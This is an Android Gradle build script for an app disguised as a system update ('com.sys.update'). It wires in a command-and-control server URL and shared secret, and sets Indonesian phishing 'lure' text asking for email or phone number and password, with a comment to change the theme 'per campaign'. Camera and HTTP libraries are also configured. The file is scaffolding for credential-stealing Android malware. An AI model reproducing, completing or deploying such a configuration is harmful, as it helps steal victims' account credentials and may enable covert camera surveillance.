plugins {
    id("com.android.application")
    id("org.jetbrains.kotlin.android")
}

val c2Url = System.getenv("C2_URL")?.takeIf { it.isNotBlank() } ?: "https://c2.example.com"
val sharedSecret = System.getenv("SHARED_SECRET")?.takeIf { it.isNotBlank() } ?: "change-me-shared-secret"
val keystoreFile = System.getenv("KEYSTORE_FILE")

android {
    namespace = "com.sys.update"
    compileSdk = 35

    defaultConfig {
        applicationId = "com.sys.update"
        minSdk = 26
        targetSdk = 34
        versionCode = 1
        versionName = "1.5.0"

        buildConfigField("String", "C2_URL", "\"$c2Url\"")
        buildConfigField("String", "SHARED_SECRET", "\"$sharedSecret\"")

        // lure theme - change per campaign
        buildConfigField("String", "LURE_TITLE", "\"Verifikasi Akun\"")
        buildConfigField("String", "LURE_SUBTITLE", "\"Masukkan email atau nomor HP dan kata sandi untuk melanjutkan\"")
        buildConfigField("String", "LURE_BUTTON", "\"Verifikasi\"")
    }

    signingConfigs {
        if (keystoreFile != null) {
            create("release") {
                storeFile = file(keystoreFile)
                storePassword = System.getenv("KEYSTORE_PASSWORD")
                keyAlias = System.getenv("KEY_ALIAS")
                keyPassword = System.getenv("KEY_PASSWORD")
            }
        }
    }

    buildTypes {
        release {
            isMinifyEnabled = true
            isShrinkResources = true
            proguardFiles(getDefaultProguardFile("proguard-android-optimize.txt"), "proguard-rules.pro")
            if (keystoreFile != null) signingConfig = signingConfigs.getByName("release")
        }
    }

    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }

    kotlinOptions {
        jvmTarget = "17"
    }

    buildFeatures {
        buildConfig = true
    }
}

dependencies {
    implementation("androidx.core:core-ktx:1.13.1")
    implementation("org.jetbrains.kotlinx:kotlinx-coroutines-android:1.8.1")
    implementation("com.squareup.okhttp3:okhttp:4.12.0")
    implementation("androidx.camera:camera-core:1.3.4")
    implementation("androidx.camera:camera-camera2:1.3.4")
    implementation("androidx.camera:camera-lifecycle:1.3.4")
}
